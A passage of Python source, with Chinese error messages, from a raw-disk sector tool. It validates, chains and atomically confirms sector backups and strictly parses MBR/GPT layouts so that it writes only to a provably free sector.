        raise ValueError('未识别的备份格式（缺少 TRSBAK4 头，可能是更旧版本或残缺文件）')
    rest = raw[len(BACKUP_MAGIC):]
    nl = rest.find(b'\n')
    if nl <= 0:
        raise ValueError('备份文件头残缺')
    try:
        header = json.loads(rest[:nl].decode('utf-8'))
    except Exception as e:
        raise ValueError('备份文件头无法解析：%s' % e)
    _validate_header_types(header)
    data = rest[nl + 1:]
    if header['data_len'] != len(data):
        raise ValueError('备份数据长度不符（文件 %d 字节，头记录 %d）'
                         % (len(data), header['data_len']))
    if not data:
        raise ValueError('备份数据为空')
    if header['sha256'] != _sha256_hex(data):
        raise ValueError('备份校验值不符（文件损坏）')
    return header, data


def _validate_backup_record(header, data):
    """复验 header/data 的类型、摘要、长度与 kind/内容一致性（直接恢复接口也必须通过）。"""
    _validate_header_types(header)
    if not isinstance(data, (bytes, bytearray)):
        raise ValueError('备份数据格式错误')
    data = bytes(data)
    if len(data) != header['data_len'] or len(data) != header['bps']:
        raise ValueError('备份数据长度 %d 与头记录/块长 %d 不符' % (len(data), header['bps']))
    if _sha256_hex(data) != header['sha256']:
        raise ValueError('备份校验值不符（数据与头不一致）')
    region = data[header['in_sector']:header['in_sector'] + 512]
    kind = classify_sector_kind(region)
    if kind != header['kind']:
        raise ValueError('备份类型与内容不一致（头为 %s，内容判定为 %s）' % (header['kind'], kind))
    return data


def validate_backup_for_disk(header, data, info, lba, in_sector, sector_offset,
                             require_strong=True):
    """严格要求当前盘与备份均为 UUID 强标识；弱标识一律拒绝（显式恢复同样要求）。"""
    cur_source = info.get('id_source') or identity_strength(info)
    cur_id = info.get('media_id') or media_identity(info)
    if not cur_id:
        raise ValueError('无法确定当前盘的介质标识，拒绝恢复')
    if cur_source != 'uuid':
        raise ValueError('当前盘介质标识不足（缺少 UUID，仅型号+容量+块长相同），'
                         '无法唯一确认属于当前盘，拒绝恢复')
    data = _validate_backup_record(header, data)
    if header.get('status') != 'confirmed':
        raise ValueError('备份状态为 %r（预备/未回读确认的记录），拒绝恢复'
                         % (header.get('status'),))
    if header.get('id_source') != 'uuid':
        raise ValueError('备份介质标识不足（缺少 UUID），拒绝恢复')
    if not header.get('media_id'):
        raise ValueError('备份缺少介质标识，无法确认属于当前盘，拒绝恢复')
    if header['media_id'] != cur_id:
        raise ValueError('备份不属于当前盘（介质标识不匹配），拒绝恢复')
    if header['total_bytes'] != int(info['total_bytes']):
        raise ValueError('备份容量与当前盘不符（备份 %d，当前 %d 字节），拒绝恢复'
                         % (header['total_bytes'], int(info['total_bytes'])))
    if header['bps'] != int(info['bps']):
        raise ValueError('备份块长与当前盘不符（备份 %d，当前 %d 字节），拒绝恢复'
                         % (header['bps'], int(info['bps'])))
    if len(data) != int(info['bps']):
        raise ValueError('备份数据长度 %d 与当前块长 %d 不符，拒绝恢复'
                         % (len(data), int(info['bps'])))
    if (header['lba'] != lba or header['in_sector'] != in_sector
            or header['sector_offset'] != sector_offset):
        raise ValueError('备份位置与当前盘几何不符（备份 LBA %d，当前 LBA %d），拒绝恢复'
                         % (header['lba'], lba))
    if header['kind'] != 'original':
        raise ValueError('该备份是写入后的快照（snapshot），不是原始扇区备份，拒绝恢复')
    return True


class _DiskLock:
    """设备级共享锁（/tmp 下按介质标识加 flock），跨用户/HOME 生效，覆盖选择/复核/变更/验证/回退。"""
    def __init__(self, info: dict):
        key = info.get('media_id') or ''
        if not key:
            raise IOError('无法确定介质标识，无法加锁')
        self.path = os.path.join(LOCK_DIR, '.lock_%s.lock' % key)
        self.fd = -1

    def __enter__(self):
        import fcntl
        try:
            os.makedirs(LOCK_DIR, exist_ok=True)
            try:
                os.chmod(LOCK_DIR, 0o1777)
            except OSError:
                pass
            try:
                fd = os.open(self.path, os.O_CREAT | os.O_RDWR, 0o666)
            except OSError:
                fd = os.open(self.path, os.O_RDONLY)
            try:
                os.chmod(self.path, 0o666)
            except OSError:
                pass
        except OSError as e:
            raise IOError('无法创建设备级锁文件（%s）' % e)
        if fd < 0:
            raise IOError('无法打开设备级锁文件')
        try:
            fcntl.flock(fd, fcntl.LOCK_EX | fcntl.LOCK_NB)
        except OSError:
            try:
                os.close(fd)
            finally:
                self.fd = -1
            raise IOError('该盘正在被另一个写盘/备份/恢复操作占用，请稍后重试')
        self.fd = fd
        return self

    def __exit__(self, exc_type, exc, tb):
        if self.fd >= 0:
            import fcntl
            try:
                fcntl.flock(self.fd, fcntl.LOCK_UN)
            finally:
                os.close(self.fd)
                self.fd = -1


def _scan_backup_files():
    root = backup_root()
    return sorted(glob.glob(os.path.join(root, '*.bak'))) if os.path.isdir(root) else []


def _non_target_equal(a: bytes, b: bytes, in_sector: int) -> bool:
    if len(a) != len(b):
        return False
    return (a[:in_sector] == b[:in_sector]
            and a[in_sector + 512:] == b[in_sector + 512:])


def _record_post_consistent(header, orig_block: bytes, data: bytes) -> bool:
    """确认当前盘面块正是该记录的预期写后块：整块摘要、目标载荷摘要与邻区均一致。"""
    in_sector = header['in_sector']
    if len(orig_block) != header['bps']:
        return False
    if _sha256_hex(orig_block) != header['post_sha256']:
        return False
    if _sha256_hex(orig_block[in_sector:in_sector + 512]) != header['payload_sha256']:
        return False
    return _non_target_equal(bytes(orig_block), data, in_sector)


def resolve_prev_chain(info, lba, in_sector, sector_offset, layout_sha, orig_block, kind):
    """写前沿已确认记录链追溯到原件根：根缺失/断链/多个不同原件一律停止自动续链。
    kind=original 时返回 None（新建链根）；kind=snapshot 时必须解析出唯一可验证根。"""
    if kind == 'original':
        return None
    cur_id = info.get('media_id') or media_identity(info)
    records = {}
    for path in _scan_backup_files():
        try:
            with open(path, 'rb') as f:
                raw = f.read()
            h, d = parse_backup(raw)
            _validate_backup_record(h, d)
            if h['status'] != 'confirmed':
                continue
            if h['media_id'] != cur_id or h['id_source'] != 'uuid':
                continue
            if (h['total_bytes'] != int(info['total_bytes'])
                    or h['bps'] != int(info['bps'])
                    or h['lba'] != lba or h['in_sector'] != in_sector
                    or h['sector_offset'] != sector_offset
                    or h['layout_sha256'] != layout_sha):
                continue
            records[h['record_id']] = (h, bytes(d))
        except Exception:
            continue
    if not records:
        raise ValueError('无法追溯到已确认原始根（该盘没有可验证的已确认记录链），'
                         '拒绝生成无根快照/自动续链写入（未修改原盘）')
    matches = []
    errors = set()
    for rid, (mh, md) in records.items():
        if not _record_post_consistent(mh, orig_block, md):
            continue
        cur = rid
        seen = set()
        root = None
        err = ''
        while True:
            if cur in seen:
                err = 'cycle'; break
            if cur not in records:
                err = 'missing'; break
            ch, cd = records[cur]
            seen.add(cur)
            if ch['prev_record_id'] == '':
                if ch['kind'] != 'original':
                    err = 'root_not_original'
                else:
                    root = (ch, cd)
                break
            prev_pair = records.get(ch['prev_record_id'])
            if prev_pair is None:
                err = 'missing_prev'; break
            ph, pd = prev_pair
            if ch['prev_sha256'] != ph['post_sha256']:
                err = 'prev_sha_mismatch'; break
            if ch['sha256'] != ch['prev_sha256']:
                err = 'link_sha_mismatch'; break
            if not _non_target_equal(cd, pd, in_sector):
                err = 'neighbor_changed'; break
            if _sha256_hex(cd[in_sector:in_sector + 512]) != ph['payload_sha256']:
                err = 'payload_sha_mismatch'; break
            cur = ch['prev_record_id']
        if err:
            errors.add(err)
            continue
        matches.append((root, mh, rid, mh['chain_id'], mh['post_sha256']))
    if not matches:
        detail = ','.join(sorted(errors)) or '未找到与当前盘面匹配的已确认前序记录'
        raise ValueError('无法追溯到可验证的已确认原始根/记录链（%s），'
                         '拒绝自动续链/生成无根快照写入（未修改原盘）' % detail)
    roots = {}
    for item in matches:
        root_hash = _sha256_hex(item[0][1])
        roots.setdefault(root_hash, []).append(item)
    if len(roots) > 1:
        raise ValueError('当前盘面存在多个不同原件/链根可解释（%d 个），'
                         '拒绝按时间或随机 record_id 消歧自动续链（未修改原盘）' % len(roots))
    group = list(roots.values())[0]
    group.sort(key=lambda x: (x[1]['created_epoch'], x[2]))
    root, mh, rid, chain_id, post_sha = group[-1]
    return dict(prev_record_id=rid, chain_id=chain_id, prev_sha256=post_sha,
                root_record_id=root[0]['record_id'])


def save_backup(kind, data, info, lba, in_sector, sector_offset, device,
                layout_sha256, post_sha256, payload_sha256,
                chain_id=None, prev_record_id='', prev_sha256=''):
    """把 v4 预备（prepared）备份持久化并完整回读校验；确认记录由 confirm_backup 落定。"""
    raw = build_backup_bytes(kind, data, info, lba, in_sector, sector_offset, device,
                             layout_sha256, post_sha256, payload_sha256,
                             chain_id=chain_id, prev_record_id=prev_record_id,
                             prev_sha256=prev_sha256, status='prepared')
    root = backup_root()
    tag = os.path.basename(info['node'])
    base = '%s_LBA%d_%s' % (tag, lba, time.strftime('%Y%m%d_%H%M%S'))
    tmp = None
    final_path = None
    created_final = False
    try:
        fd, tmp = tempfile.mkstemp(dir=root, prefix=base + '.', suffix='.tmp')
        with os.fdopen(fd, 'wb') as f:
            f.write(raw)
            f.flush()
            os.fsync(f.fileno())
        with open(tmp, 'rb') as f:
            back = f.read()
        if back != raw:
            raise IOError('备份文件回读内容不一致')
        header, bdata = parse_backup(back)
        if bdata != bytes(data) or header.get('kind') != kind or header.get('status') != 'prepared':
            raise IOError('备份文件回读校验不一致')
        n = 0
        while True:
            name = base + ('' if n == 0 else '_%d' % n) + '.bak'
            candidate = os.path.join(root, name)
            try:
                os.link(tmp, candidate)
                final_path = candidate
                created_final = True
                break
            except FileExistsError:
                n += 1
                if n > 10000:
                    raise IOError('无法生成不重名的备份文件名')
        os.unlink(tmp)
        tmp = None
        with open(final_path, 'rb') as f:
            back2 = f.read()
        if back2 != raw:
            raise IOError('备份文件落盘后校验不一致')
        return os.path.basename(final_path), final_path, header
    except Exception as e:
        if tmp and os.path.exists(tmp):
            try:
                os.remove(tmp)
            except Exception:
                pass
        if created_final and final_path and os.path.exists(final_path):
            try:
                os.remove(final_path)
            except Exception:
                pass
        raise IOError('备份原扇区失败，已中止写入（未修改原盘）：%s' % e)


def confirm_backup(path: str, header: dict, data: bytes):
    """把预备记录原子更新为 confirmed（已回读确认），回读校验；失败抛 IOError。"""
    h2 = dict(header)
    h2['status'] = 'confirmed'
    raw = serialize_backup(h2, bytes(data))
    root = os.path.dirname(path)
    tmp = None
    try:
        fd, tmp = tempfile.mkstemp(dir=root, prefix='.confirm.', suffix='.tmp')
        with os.fdopen(fd, 'wb') as f:
            f.write(raw)
            f.flush()
            os.fsync(f.fileno())
        with open(tmp, 'rb') as f:
            back = f.read()
        if back != raw:
            raise IOError('确认记录回读不一致')
        os.replace(tmp, path)
        tmp = None
        with open(path, 'rb') as f:
            back2 = f.read()
        h3, d3 = parse_backup(back2)
        if h3.get('status') != 'confirmed' or d3 != bytes(data) or back2 != raw:
            raise IOError('确认记录落盘校验不一致')
        return h3
    except Exception as e:
        if tmp and os.path.exists(tmp):
            try:
                os.remove(tmp)
            except Exception:
                pass
        raise IOError('备份记录确认失败：%s' % e)


def find_backup_for_disk(dev, info=None):
    """按介质标识/容量/块长/位置/布局/当前盘面摘要匹配已确认原件；
    多个不同原件均符合当前盘面时停止自动选择；逐文件隔离坏头。"""
    info = info or disk_info(dev)
    bps = int(info['bps'] or 512)
    sector_off, in_sector, lba = _payload_offset(int(info['total_bytes']), bps)
    files = _scan_backup_files()
    if not files:
        raise ValueError('没有找到该盘的原始扇区备份')
    cur_id = info.get('media_id') or media_identity(info)
    if not cur_id:
        raise ValueError('无法确定当前盘的介质标识，拒绝恢复')
    if (info.get('id_source') or identity_strength(info)) != 'uuid':
        raise ValueError('当前盘介质标识不足（缺少 UUID，仅型号+容量+块长相同），'
                         '无法唯一确认属于当前盘，拒绝恢复')
    fcur, errs = _open_disk_read(info)
    if fcur is None:
        raise ValueError('无法读取当前盘面核对备份：%s' % '；'.join(errs))
    try:
        with fcur:
            fcur.seek(sector_off)
            cur = fcur.read(bps)
        if len(cur) != bps:
            raise ValueError('读取当前目标块失败（%d/%d 字节）' % (len(cur), bps))
    except ValueError:
        raise
    except Exception as e:
        raise ValueError('读取当前盘面失败：%s' % e)
    saw_legacy = saw_snapshot = saw_mismatch = saw_corrupt = saw_prepared = False
    saw_prepared_explain = False
    prepared_explain_hashes = set()
    saw_layout = saw_post = saw_gpt = False
    matched = []
    for path in files:
        try:
            with open(path, 'rb') as f:
                raw = f.read()
        except Exception:
            saw_corrupt = True
            continue
        try:
            header, data = parse_backup(raw)
        except Exception as e:
            msg = str(e)
            if '旧版' in msg or '格式' in msg or '未识别' in msg:
                saw_legacy = True
            else:
                saw_corrupt = True
            continue
        try:
            if header.get('status') != 'confirmed':
                saw_prepared = True
                try:
                    pdata = _validate_backup_record(header, data)
                    if (header.get('id_source') == 'uuid' and header['media_id'] == cur_id
                            and not header['media_id'] == ''
                            and header['total_bytes'] == int(info['total_bytes'])
                            and header['bps'] == int(info['bps'])
                            and header['lba'] == lba and header['in_sector'] == in_sector
                            and header['sector_offset'] == sector_off):
                        lay_p, _ = _layout_snapshot(info, override=(sector_off, in_sector, pdata))
                        if lay_p and lay_p.get('valid') and lay_p['fingerprint'] == header['layout_sha256']:
                            post_hit = (_sha256_hex(cur) == header['post_sha256']
                                        and _non_target_equal(cur, pdata, in_sector)
                                        and _sha256_hex(cur[in_sector:in_sector + 512])
                                        == header['payload_sha256'])
                            if bytes(cur) == pdata or post_hit:
                                saw_prepared_explain = True
                                prepared_explain_hashes.add(_sha256_hex(pdata))
                except Exception:
                    pass
                continue
            if header.get('kind') == 'snapshot':
                if (header.get('media_id') == cur_id
                        and header.get('total_bytes') == int(info['total_bytes'])):
                    saw_snapshot = True
                continue
            validate_backup_for_disk(header, data, info, lba, in_sector, sector_off)
            lay_obj, _ = _layout_snapshot(info, override=(sector_off, in_sector, data))
            if not lay_obj or not lay_obj.get('valid') or lay_obj['fingerprint'] != header['layout_sha256']:
                saw_layout = True
                continue
            if _layout_meta_overlap(lay_obj, sector_off, bps):
                saw_gpt = True
                continue
            records = allowed_post_states(header, data, info, lba, in_sector, sector_off)
            if verify_post_state(header, data, cur, in_sector, bps, records):
                saw_post = True
                continue
            matched.append((header['created_epoch'], header['record_id'], path, header, data))
        except Exception:
            saw_mismatch = True
            continue
    if saw_prepared_explain:
        if not matched or any(_sha256_hex(item[4]) not in prepared_explain_hashes for item in matched):
            raise ValueError('发现可解释当前盘面状态的预备/未确认（prepared）备份记录，未完成回读确认；'
                             '为防止回落到错误旧原件，拒绝自动恢复，请人工核对备份目录后再试')
    if not matched:
        if saw_prepared:
            raise ValueError('只找到预备/未确认（prepared）备份记录，未完成回读确认，拒绝自动恢复')
        if saw_gpt:
            raise ValueError('找到的备份目标区落在 GPT 元数据区域，本版本禁止恢复覆盖 GPT 元数据的备份')
        if saw_snapshot:
            raise ValueError('只找到写入后的快照备份（snapshot），没有原始扇区备份，拒绝恢复')
        if saw_legacy:
            raise ValueError('找到的备份是旧版或未识别格式（v2/v3 与当前 v4 不兼容），'
                             '缺少记录链/状态与严格校验，已拒绝；请重新制作备份')
        if saw_layout:
            raise ValueError('找到的备份但当前磁盘布局与备份记录不一致，拒绝自动恢复')
        if saw_post:
            raise ValueError('找到的备份但当前盘面摘要与已验证写入记录不符，拒绝自动恢复')
        if saw_corrupt:
            raise ValueError('找到的备份文件残缺、时间字段无效、断链或校验失败，已拒绝恢复')
        if saw_mismatch:
            raise ValueError('找到的备份与当前盘的介质标识/容量/块长/位置不匹配，拒绝恢复')
        raise ValueError('没有找到该盘的原始扇区备份')
    distinct = {}
    for item in matched:
        distinct.setdefault(_sha256_hex(item[4]), item)
    if len(distinct) > 1:
        raise ValueError('找到多份均与当前盘面匹配的不同原始备份（%d 份），无法自动确定，'
                         '请用 --bak 明确指定备份文件' % len(distinct))
    matched.sort(key=lambda x: (x[0], x[1]))
    _, _, path, header, data = matched[-1]
    return path, header, data


def allowed_post_states(header, header_data, info, lba, in_sector, sector_offset):
    """通过已确认记录链构建可接受记录列表；逐条验证前后块连续性、目标摘要与邻区不变。"""
    if header.get('status') != 'confirmed':
        return []
    hdata = _validate_backup_record(header, header_data)
    records = {header['record_id']: (header, bytes(hdata))}
    changed = True
    while changed:
        changed = False
        for path in _scan_backup_files():
            try:
                with open(path, 'rb') as f:
                    raw = f.read()
                h, d = parse_backup(raw)
                _validate_backup_record(h, d)
                if h['status'] != 'confirmed':
                    continue
                if h['kind'] != 'snapshot':
                    continue
                if h['chain_id'] != header['chain_id']:
                    continue
                if (h['media_id'] != header['media_id']
                        or h['total_bytes'] != header['total_bytes']
                        or h['bps'] != header['bps']
                        or h['lba'] != lba or h['in_sector'] != in_sector
                        or h['sector_offset'] != sector_offset
                        or h['layout_sha256'] != header['layout_sha256']):
                    continue
                if h['record_id'] in records:
                    continue
                prev = records.get(h['prev_record_id'])
                if prev is None:
                    continue
                phead, pdata = prev
                if h['prev_sha256'] != phead['post_sha256']:
                    continue
                if h['sha256'] != h['prev_sha256']:
                    continue
                if not _non_target_equal(d, pdata, in_sector):
                    continue
                if _sha256_hex(d[in_sector:in_sector + 512]) != phead['payload_sha256']:
                    continue
                records[h['record_id']] = (h, bytes(d))
                changed = True
            except Exception:
                continue
    return list(records.values())


# ─────────────────── 布局严格解析 / 空闲判定 / 指纹 ───────────────────
def _le16(b, o):
    return struct.unpack_from('<H', b, o)[0]


def _le32(b, o):
    return struct.unpack_from('<I', b, o)[0]


def _le64(b, o):
    return struct.unpack_from('<Q', b, o)[0]


def _is_zero(b: bytes) -> bool:
    return all(x == 0 for x in b)


def _crc32(data) -> int:
    return zlib.crc32(bytes(data)) & 0xFFFFFFFF


def _check_gpt_header(hdr, bps: int, label: str) -> str:
    if not hdr or len(hdr) != bps or hdr[:8] != b'EFI PART':
        return 'GPT %s无效' % label
    hsize = _le32(hdr, 12)
    if hsize < 92 or hsize > bps:
        return 'GPT %s长度无效' % label
    tmp = bytearray(hdr[:hsize])
    tmp[16:20] = b'\x00\x00\x00\x00'
    if _crc32(tmp) != _le32(hdr, 16):
        return 'GPT %s CRC 校验失败' % label
    return ''


def analyze_layout(block0, read_block, total_bytes: int, bps: int):
    """严格解析 MBR/GPT 布局（MBR 分区 LBA 按设备逻辑块计，保留独立 512 字节目标偏移语义）；
    校验状态位、表项、交叠、越界、逻辑块边界、GPT GUID/CRC/主备一致与无溢出范围。
    返回 dict(valid, error, fingerprint, ranges=[(start,end,is_meta,desc)])。"""
    res = dict(valid=False, error='', fingerprint='', ranges=[])
    if not block0 or len(block0) != bps:
        res['error'] = '读不到首块'; return res
    if bps < 512 or bps > 65536 or (bps & (bps - 1)) != 0:
        res['error'] = '块长无效'; return res
    if total_bytes <= 0 or total_bytes % bps != 0:
        res['error'] = '磁盘容量无效'; return res
    total_blocks = total_bytes // bps
    if len(block0) < 512 or block0[510:512] != b'\x55\xaa':
        res['error'] = '首块无有效分区表签名'; return res
    entries = []
    for i in range(4):
        off = 446 + i * 16
        status = block0[off]
        ptype = block0[off + 4]
        start = _le32(block0, off + 8)
        count = _le32(block0, off + 12)
        if status not in (0x00, 0x80):
            res['error'] = 'MBR 表项状态位无效（0x%02x）' % status; return res
        if ptype == 0:
            if start != 0 or count != 0:
                res['error'] = 'MBR 空表项残留非零起始/扇区数'; return res
            continue
        if start == 0 or count == 0:
            res['error'] = 'MBR 表项残缺（类型 0x%02x，起始 %d，块数 %d）' % (ptype, start, count); return res
        if start >= total_blocks or count > total_blocks - start:
            res['error'] = 'MBR 分区越界（起始块 %d，块数 %d，磁盘 %d 块）' % (start, count, total_blocks); return res
        a = start * bps
        b = (start + count) * bps
        entries.append((ptype, start, count, a, b))
    if not entries:
        res['error'] = '无有效分区表项（空/无效 MBR）'; return res
    for i in range(len(entries)):
        for j in range(i + 1, len(entries)):
            if entries[i][3] < entries[j][4] and entries[j][3] < entries[i][4]:
                res['error'] = 'MBR 分区存在交叠'; return res
    has_gpt = any(e[0] == 0xEE for e in entries)
    if not has_gpt:
        def _is_efi_header(blk):
            return bool(blk) and len(blk) == bps and blk[:8] == b'EFI PART'
        if _is_efi_header(read_block(1)) or _is_efi_header(read_block(total_blocks - 1)):
            res['error'] = '检测到 GPT 主/备头但 MBR 保护分区缺失或类型损坏，布局冲突'
            return res
    if has_gpt:
        if len(entries) != 1:
            res['error'] = 'GPT 保护分区与其它 MBR 表项矛盾'; return res
        ptype, start, count, a, b = entries[0]
        expected_prot = min(total_blocks - 1, 0xFFFFFFFF)
        if start != 1 or count != expected_prot:
            res['error'] = 'GPT 保护分区范围异常（起始逻辑块 %d，块数 %d，应为 1/%d）' % (
                start, count, expected_prot); return res
        hdr = read_block(1)
        perr = _check_gpt_header(hdr, bps, '主头')
        if perr:
            res['error'] = perr; return res
        my_lba = _le64(hdr, 24); alt_lba = _le64(hdr, 32)
        first_usable = _le64(hdr, 40); last_usable = _le64(hdr, 48)
        part_lba = _le64(hdr, 72); num = _le32(hdr, 80); esz = _le32(hdr, 84)
        if my_lba != 1 or alt_lba != total_blocks - 1:
            res['error'] = 'GPT 主头 LBA 字段矛盾'; return res
        if num == 0 or num > 4096 or esz < 128 or esz > 1024 or (esz & (esz - 1)) != 0:
            res['error'] = 'GPT 分区项参数无效'; return res
        ent_bytes = num * esz
        ent_blocks = (ent_bytes + bps - 1) // bps
        if part_lba < 2 or part_lba > total_blocks - 1 or ent_blocks > (total_blocks - 1) - part_lba:
            res['error'] = 'GPT 主分区项区域越界'; return res
        if first_usable < part_lba + ent_blocks or first_usable > last_usable:
            res['error'] = 'GPT 可用区间字段矛盾'; return res
        if last_usable > total_blocks - 1 - ent_blocks - 1:
            res['error'] = 'GPT 可用区间与备份分区表交叠'; return res
        if _is_zero(hdr[56:72]):
            res['error'] = 'GPT 磁盘 GUID 为空'; return res
        primary_blocks = []
        raw = bytearray()
        for k in range(ent_blocks):
            blk = read_block(part_lba + k)
            if not blk or len(blk) != bps:
                res['error'] = '读 GPT 主分区项失败'; return res
            primary_blocks.append(blk)
            raw.extend(blk)
        if _crc32(raw[:ent_bytes]) != _le32(hdr, 88):
            res['error'] = 'GPT 主分区项 CRC 校验失败'; return res
        pranges = []
        for i in range(num):
            e = raw[i * esz:(i + 1) * esz]
            if len(e) < 128:
                res['error'] = 'GPT 分区项长度不足'; return res
            if _is_zero(e[0:16]):
                if not _is_zero(e[32:48]):
                    res['error'] = 'GPT 空表项残留起始/结束 LBA'; return res
                continue
            s_lba = _le64(e, 32); en_lba = _le64(e, 40)
            if s_lba > en_lba or s_lba < first_usable or en_lba > last_usable or en_lba >= total_blocks:
                res['error'] = 'GPT 分区 #%d 范围无效' % (i + 1); return res
            pranges.append((s_lba * bps, (en_lba + 1) * bps, 'GPT 分区 #%d' % (i + 1)))
        for i in range(len(pranges)):
            for j in range(i + 1, len(pranges)):
                if pranges[i][0] < pranges[j][1] and pranges[j][0] < pranges[i][1]:
                    res['error'] = 'GPT 分区存在交叠'; return res
        meta_ranges = [
            (part_lba * bps, (part_lba + ent_blocks) * bps, '主 GPT 分区项区域'),
            ((total_blocks - 1 - ent_blocks) * bps, total_blocks * bps,
             '备份 GPT 分区表/头区域'),
        ]
        for ps, pe, _ in pranges:
            for ms, me, _ in meta_ranges:
                if ps < me and ms < pe:
                    res['error'] = 'GPT 分区与分区表元数据交叠'; return res
        bak_lba = total_blocks - 1 - ent_blocks
        bak_hdr = read_block(total_blocks - 1)
        berr = _check_gpt_header(bak_hdr, bps, '备份头')
        if berr:
            res['error'] = berr; return res
        b_my = _le64(bak_hdr, 24); b_alt = _le64(bak_hdr, 32)
        b_first = _le64(bak_hdr, 40); b_last = _le64(bak_hdr, 48)
        b_part = _le64(bak_hdr, 72); b_num = _le32(bak_hdr, 80); b_esz = _le32(bak_hdr, 84)
        if (b_my != total_blocks - 1 or b_alt != 1 or b_part != bak_lba
                or b_num != num or b_esz != esz or b_first != first_usable or b_last != last_usable):
            res['error'] = 'GPT 备份头字段与主头矛盾'; return res
        if bak_hdr[56:72] != hdr[56:72]:
            res['error'] = 'GPT 主/备磁盘 GUID 不一致'; return res
        if _le32(bak_hdr, 88) != _le32(hdr, 88):
            res['error'] = 'GPT 主/备分区项 CRC 不一致'; return res
        backup_blocks = []
        backup_raw = bytearray()
        for k in range(ent_blocks):
            blk = read_block(bak_lba + k)
            if not blk or len(blk) != bps:
                res['error'] = '读 GPT 备份分区项失败'; return res
            backup_blocks.append(blk)
            backup_raw.extend(blk)
        if _crc32(backup_raw[:ent_bytes]) != _le32(bak_hdr, 88):
            res['error'] = 'GPT 备份分区项 CRC 校验失败'; return res
        if bytes(backup_raw) != bytes(raw):
            res['error'] = 'GPT 主/备份分区项不一致'; return res
        h = hashlib.sha256()
        for blk in [block0, hdr] + primary_blocks + [bak_hdr] + backup_blocks:
            h.update(blk)
        res.update(valid=True, fingerprint=h.hexdigest(),
                   ranges=[(s, e, False, d) for s, e, d in pranges] +
                          [(s, e, True, d) for s, e, d in meta_ranges])
        return res
    rs = [(a, b, False, 'MBR 分区') for _, _, _, a, b in entries]
    res.update(valid=True, fingerprint=_sha256_hex(block0), ranges=rs)
    return res


def target_region_status(block0: bytes, read_block, total_bytes: int, bps: int,
                         target_off: int, target_len: int):
    """判断目标区间能否被证明不在任何分区/分区表元数据内（纯函数，便于测试）。
    矛盾/越界/残缺布局一律归为未知；目标块已有数据也不空闲。"""
    lay = analyze_layout(block0, read_block, total_bytes, bps)
    if not lay['valid']:
        return False, '分区布局无效/未知（%s），无法证明目标扇区空闲' % lay['error']
    tb = read_block(target_off // bps)
    if not tb or len(tb) != bps:
        return False, '读目标扇区失败（整块不足），无法证明目标扇区空闲'
    t_start, t_end = target_off, target_off + target_len
    for a, b, is_meta, desc in lay['ranges']:
        if a < t_end and t_start < b:
            return False, '目标扇区落在 %s 内' % desc
    if not _is_zero(tb):
        return False, '目标扇区已有数据，无法证明目标扇区空闲'
    return True, '目标扇区位于所有分区/分区表元数据之外且当前为空'


def layout_fingerprint_from_blocks(block0, read_block, total_bytes, bps) -> str:
    lay = analyze_layout(block0, read_block, total_bytes, bps)
    return lay['fingerprint'] if lay['valid'] else ''


def _pread_full(fd: int, n: int, off: int) -> bytes:
    out = bytearray()
    pos = off
    while len(out) < n:
        try:
            chunk = os.pread(fd, n - len(out), pos)
        except OSError:
            return b''
        if not chunk:
            break
        out.extend(chunk)
        pos += len(chunk)
    return bytes(out)


def _layout_from_fd(fd: int, info: dict, override=None):
    bps = int(info['bps'] or 512)
    total = int(info['total_bytes'])
    target_block = None
    if override is not None:
        t_off, in_sector, data = override
        target_block = t_off // bps
    def read_block(n):
        try:
            blk = _pread_full(fd, bps, int(n) * bps)
        except Exception:
            return b''
        if target_block is not None and n == target_block and len(blk) == bps:
            b = bytearray(blk)
            b[in_sector:in_sector + 512] = data[in_sector:in_sector + 512]
            return bytes(b)
        return blk
    block0 = read_block(0)
    return analyze_layout(block0, read_block, total, bps), read_block


def _open_disk_read(info: dict):
    errs = []
    for path in (info['raw'], info['node']):
        try:
            return open(path, 'rb'), errs
        except OSError as e:
            errs.append('%s -> %s(%s)' % (path, e.strerror or e, e.errno))
    return None, errs


def _layout_snapshot(info: dict, override=None, read_target=False):
    """按路径只读解析布局；返回 (lay, 当前目标块原始字节或 b'' 或 None)。"""
    f, _ = _open_disk_read(info)
    if f is None:
        return None, b''
    try:
        fd = f.fileno()
        lay, _ = _layout_from_fd(fd, info, override)
        bps = int(info['bps'] or 512)
        sector_off, _, _ = _payload_offset(int(info['total_bytes']), bps)
        tb = _pread_full(fd, bps, sector_off) if read_target else b''
        return lay, tb
    finally:
        try:
            f.close()
        except OSError:
            pass


def _layout_meta_overlap(lay, target_off: int, target_len: int):
    """返回目标区间落入的 GPT 元数据区域描述；没有返回空串。"""
    if not lay or not lay.get('valid'):
        return ''
    t_start, t_end = target_off, target_off + target_len
    for a, b, is_meta, desc in lay['ranges']:
        if is_meta and a < t_end and t_start < b:
            return desc
    return ''


def _target_state_from_layout(lay, target_block: bytes, bps: int, target_off: int,
                              target_len: int):
    """返回 (state, reason)：'idle' | 'occupied' | 'forbidden'。
    先校验目标块整块可读，再判占用；读取失败一律 forbidden 并在卸载/变更前停止。"""
    if lay is None or not lay.get('valid'):
        return 'forbidden', '分区布局无效/未知（%s），无法证明目标扇区空闲' % (
            (lay or {}).get('error') or '无法读取布局')
    if not target_block or len(target_block) != bps:
        return 'forbidden', '读目标扇区失败（整块不足 %d 字节），无法证明目标扇区空闲，已停止' % bps
    t_start, t_end = target_off, target_off + target_len
    for a, b, is_meta, desc in lay['ranges']:
        if a < t_end and t_start < b:
            if is_meta:
                return 'forbidden', ('不支持的布局：目标扇区落在 %s，写入会破坏/恢复 GPT 元数据；'
                                     '本版本禁止覆盖 GPT 元数据，请换用 MBR/非 GPT 专用盘' % desc)
            return 'occupied', '目标扇区落在 %s 内' % desc
    if not _is_zero(target_block):
        return 'occupied', '目标扇区已有数据'
    return 'idle', '目标扇区位于所有分区/分区表元数据之外且当前为空'


def layout_fingerprint(info: dict, override=None) -> str:
    lay, _ = _layout_snapshot(info, override)
    return lay['fingerprint'] if lay and lay.get('valid') else ''


def check_target_idle(dev: str, info: dict = None):
    """只读检查目标扇区能否被证明空闲。返回 (idle, reason)。"""
    info = info or disk_info(dev)
    bps = int(info['bps'] or 512)
    sector_off, _, _ = _payload_offset(int(info['total_bytes']), bps)
    lay, tb = _layout_snapshot(info, read_target=True)
    if lay is None:
        return False, '无法只读打开设备检查分区表'
    state, reason = _target_state_from_layout(lay, tb, bps, sector_off, bps)
    return state == 'idle', reason


# ─────────────────── 卸载 / 关联卷检查 ───────────────────
def _mounted_volumes(diskname: str):
    """从 mount 输出取挂载卷；命令失败返回 None（未知），与确实无挂载区分。"""
    r = _sp.run(['mount'], capture_output=True, text=True)
    if r.returncode != 0:
        return None
    out = r.stdout or ''
    vols = []
    for line in out.splitlines():
